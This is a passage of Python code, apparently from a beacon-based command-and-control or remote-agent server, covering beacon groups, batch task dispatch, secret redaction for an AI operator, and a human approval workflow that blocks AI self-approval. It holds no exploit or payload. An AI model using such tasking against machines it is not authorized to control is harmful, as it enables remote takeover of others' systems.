            name = str(args.get("name", "")).strip()
            if not name:
                raise RuntimeErrorBase("group name is required")
            record["name"] = name
        if "beacon_ids" in args:
            record["beacon_ids"] = list(dict.fromkeys(args.get("beacon_ids") or []))
        if "batch_tasks" in args or "auto_tasks" in args:
            record["batch_tasks"] = self._normalize_auto_tasks(args.get("batch_tasks") or args.get("auto_tasks") or [])
            record.pop("auto_tasks", None)
        record["updated_at"] = now_iso()
        self.store.write_json(f"groups/{group_id}/group.json", record)
        self.store.event("group.updated", {"group_id": group_id})
        return record

    def _delete_group(self, group_id: str) -> dict:
        record = self.store.read_json(f"groups/{group_id}/group.json")
        if not record:
            raise RuntimeErrorBase("group not found")
        self.store.delete(f"groups/{group_id}")
        default = self.store.read_json("auto/default_group.json", default={}) or {}
        if str(default.get("group_id") or "") == group_id:
            self.store.write_json("auto/default_group.json", {"group_id": "", "updated_at": now_iso()})
        self.store.event("group.deleted", {"group_id": group_id})
        return {"id": group_id, "deleted": True}

    def _global_auto_tasks(self) -> list[dict]:
        record = self.store.read_json("auto/global.json", default={"tasks": []})
        return self._normalize_auto_tasks(record.get("tasks") or [])

    def _auto_tasks_for_beacon(self, beacon_id: str) -> list[dict]:
        tasks = self._global_auto_tasks()
        if not tasks:
            return []
        beacon = self.store.read_json(f"beacons/{beacon_id}/beacon.json", default=None)
        matched = []
        for task in tasks:
            if not (task.get("filters") or {}):
                matched.append(task)
            elif isinstance(beacon, dict) and beacon and self._auto_task_matches_beacon(task, beacon):
                matched.append(task)
        return matched


    def _batch_dispatch_group(self, args: dict) -> dict:
        group_id = str(args.get("group_id", ""))
        group = self.store.read_json(f"groups/{group_id}/group.json")
        if not group:
            raise RuntimeErrorBase("group not found")
        tasks = self._normalize_auto_tasks(args.get("tasks") or group.get("batch_tasks") or group.get("auto_tasks") or [])
        if not tasks:
            raise RuntimeErrorBase("no tasks configured for group")
        created = []
        skipped = []
        filtered = []
        for beacon_id in group.get("beacon_ids") or []:
            try:
                self._require_online_beacon(beacon_id)
            except Exception:
                skipped.append(beacon_id)
                continue
            beacon = self.store.read_json(f"beacons/{beacon_id}/beacon.json", default=None)
            for template in tasks:
                if not self._auto_task_matches_beacon(template, beacon or {}):
                    filtered.append({"beacon_id": beacon_id, "command": template.get("command") or template.get("plugin")})
                    continue
                task = self.tasks.create_task(
                    beacon_id,
                    plugin=template["plugin"],
                    args=template.get("args") or {},
                    display=template.get("command") or template["plugin"],
                    risk="R1",
                )
                created.append(task)
        return {"group_id": group_id, "created": created, "skipped": skipped, "filtered": filtered}

    @classmethod
    def _redact_task_for_ai(cls, task: dict) -> dict:
        if not isinstance(task, dict):
            return task
        out = dict(task)
        if "args" in out:
            out["args"] = cls._redact_secrets(out.get("args") or {})
        if "result" in out and isinstance(out.get("result"), dict):
            out["result"] = cls._redact_secrets(out["result"])
        return out

    @classmethod
    def _redact_secrets(cls, value, key: str = ""):
        sensitive = {"source", "content", "content_b64", "code", "token", "key", "key_b64", "secret", "password", "data", "download_url", "url"}
        if key.lower() in sensitive:
            raw = value if isinstance(value, (str, bytes)) else json.dumps(value, ensure_ascii=False, default=str)
            if isinstance(raw, str):
                raw = raw.encode("utf-8", "replace")
            return {"redacted": True, "sha256": hashlib.sha256(raw).hexdigest()}
        if isinstance(value, dict):
            return {str(k): cls._redact_secrets(v, str(k)) for k, v in value.items()}
        if isinstance(value, list):
            return [cls._redact_secrets(item, "") for item in value]
        return value

    def _create_approval(self, action: str, args: dict, actor: str = "ai", note: str = "") -> dict:
        approval_id = new_id("appr_")
        record = {
            "id": approval_id,
            "action": action,
            "args": args,
            "note": str(note or "未提供备注"),
            "actor": actor,
            "status": "pending",
            "created_at": now_iso(),
        }
        self.store.write_json(f"approvals/{approval_id}.json", record)
        self.store.event("approval.created", {"approval_id": approval_id, "action": action})
        return record

    def _list_approvals(self, status: str | None = None, redact: bool = False) -> list[dict]:
        out = []
        for path in self.store.list_files("approvals", "*.json"):
            record = self.store.read_json(f"approvals/{path.name}")
            if record and (not status or status == "all" or record.get("status") == status):
                out.append(self._redact_secrets(record) if redact else record)
        return sorted(out, key=lambda item: item.get("created_at", ""), reverse=True)

    def _approval_history(self, args: dict | None = None, redact: bool = False) -> dict:
        """Return paginated approval audit history with approver identity."""
        args = args or {}
        records = []
        counts = {"all": 0, "processed": 0, "pending": 0, "approved": 0, "rejected": 0, "failed": 0}
        for path in self.store.list_files("approvals", "*.json"):
            record = self.store.read_json(f"approvals/{path.name}")
            if not record:
                continue
            records.append(record)
            counts["all"] += 1
            state = str(record.get("status") or "")
            if state in counts:
                counts[state] += 1
            if state in {"approved", "rejected", "failed"}:
                counts["processed"] += 1
        requested_status = str(args.get("status") or "processed").strip().lower()
        if requested_status in {"", "history", "processed"}:
            allowed_statuses = {"approved", "rejected", "failed"}
            requested_status = "processed"
        elif requested_status == "all":
            allowed_statuses = None
        else:
            allowed_statuses = {requested_status}
        approver_filter = str(args.get("approver") or "").strip().lower()
        query = str(args.get("q") or args.get("query") or "").strip().lower()
        filtered = []
        for record in records:
            state = str(record.get("status") or "")
            if allowed_statuses is not None and state not in allowed_statuses:
                continue
            resolved_by = str(record.get("approved_by") or record.get("rejected_by") or "")
            if approver_filter and resolved_by.lower() != approver_filter:
                continue
            if query:
                haystack = " ".join([
                    str(record.get("id") or ""),
                    str(record.get("action") or ""),
                    str(record.get("note") or ""),
                    str(record.get("actor") or ""),
                    resolved_by,
                    str(record.get("approved_via") or record.get("rejected_via") or ""),
                    json.dumps(record.get("args") or {}, ensure_ascii=False, default=str),
                ]).lower()
                if query not in haystack:
                    continue
            filtered.append(record)
        filtered.sort(
            key=lambda item: (
                str(item.get("resolved_at") or item.get("created_at") or ""),
                str(item.get("id") or ""),
            ),
            reverse=True,
        )
        try:
            page_size = int(args.get("page_size") or args.get("limit") or 50)
        except (TypeError, ValueError):
            page_size = 50
        page_size = max(1, min(page_size, 200))
        total = len(filtered)
        total_pages = max(1, (total + page_size - 1) // page_size)
        try:
            page = int(args.get("page") or 1)
        except (TypeError, ValueError):
            page = 1
        page = max(1, min(page, total_pages))
        start = (page - 1) * page_size
        page_items = []
        for record in filtered[start:start + page_size]:
            item = dict(record)
            item["resolved_by"] = str(record.get("approved_by") or record.get("rejected_by") or "")
            item["handled_via"] = str(record.get("approved_via") or record.get("rejected_via") or "")
            page_items.append(self._redact_secrets(item) if redact else item)
        approvers = sorted({
            str(item.get("approved_by") or item.get("rejected_by") or "")
            for item in records
            if item.get("approved_by") or item.get("rejected_by")
        })
        return {
            "items": page_items,
            "total": total,
            "page": page,
            "page_size": page_size,
            "total_pages": total_pages,
            "has_prev": page > 1,
            "has_next": page < total_pages,
            "status": requested_status,
            "counts": counts,
            "page_sizes": [10, 20, 50, 100, 150, 200],
            "approvers": approvers,
        }

    async def _approve_all_approvals(self, approver_actor: str = "human") -> dict:
        pending = self._list_approvals(status="pending")
        results = []
        for record in pending:
            try:
                results.append(await self._approve_approval(record["id"], approver_actor, via="approve_all"))
            except Exception as exc:
                results.append({"id": record.get("id"), "status": "error", "error": str(exc)})
        approved_ids = [str(r.get("id") or "") for r in results if r.get("status") == "approved"]
        failed_ids = [str(r.get("id") or "") for r in results if r.get("status") != "approved"]
        return {
            "approved": len(approved_ids),
            "failed": len(failed_ids),
            "approved_ids": approved_ids,
            "failed_ids": failed_ids,
            "approved_by": approver_actor,
            "via": "approve_all",
            "results": results,
        }

    def _reject_all_approvals(self, approver_actor: str = "human") -> dict:
        pending = self._list_approvals(status="pending")
        results = []
        for record in pending:
            try:
                results.append(self._reject_approval(record["id"], actor=approver_actor, via="reject_all"))
            except Exception as exc:
                results.append({"id": record.get("id"), "status": "error", "error": str(exc)})
        rejected_ids = [str(r.get("id") or "") for r in results if r.get("status") == "rejected"]
        return {
            "rejected": len(rejected_ids),
            "rejected_ids": rejected_ids,
            "rejected_by": approver_actor,
            "via": "reject_all",
            "results": results,
        }

    async def _approve_approval(self, approval_id: str, approver_actor: str = "human", via: str = "single") -> dict:
        with self._lock:
            record = self.store.read_json(f"approvals/{approval_id}.json")
            if not record:
                raise RuntimeErrorBase("approval not found")
            if record.get("status") != "pending":
                return record
            if approver_actor == "ai_approval" and record.get("actor") == "ai_approval":
                raise RuntimeErrorBase("an AI approval token cannot approve its own operation")
            record["status"] = "approving"
            record["approved_by"] = approver_actor
            record["approved_via"] = str(via or "single")
            record["resolved_at"] = now_iso()
            self.store.write_json(f"approvals/{approval_id}.json", record)
        try:
            result = await self._dispatch(record["action"], record.get("args") or {}, actor=approver_actor)
        except Exception as exc:
            record["status"] = "failed"
            record["error"] = str(exc) or "operation failed"
            record["resolved_at"] = now_iso()
            self.store.write_json(f"approvals/{approval_id}.json", record)
            self.store.event("approval.failed", {"approval_id": approval_id, "action": record["action"], "error": record["error"]})
            raise
        record["status"] = "approved"
        record["result"] = result
        self.store.write_json(f"approvals/{approval_id}.json", record)
        self.store.event("approval.approved", {"approval_id": approval_id, "action": record["action"], "actor": approver_actor})
        return record

    def _reject_approval(self, approval_id: str, suggestion: str = "", actor: str = "human", via: str = "single") -> dict:
        with self._lock:
            record = self.store.read_json(f"approvals/{approval_id}.json")
            if not record:
                raise RuntimeErrorBase("approval not found")
            if record.get("status") != "pending":
                return record
            record["status"] = "rejected"
            record["suggestion"] = suggestion
            record["rejected_by"] = actor
            record["rejected_via"] = str(via or "single")
            record["resolved_at"] = now_iso()
            self.store.write_json(f"approvals/{approval_id}.json", record)
        self.store.event("approval.rejected", {"approval_id": approval_id, "action": record["action"], "suggestion": suggestion, "actor": actor})
        return record
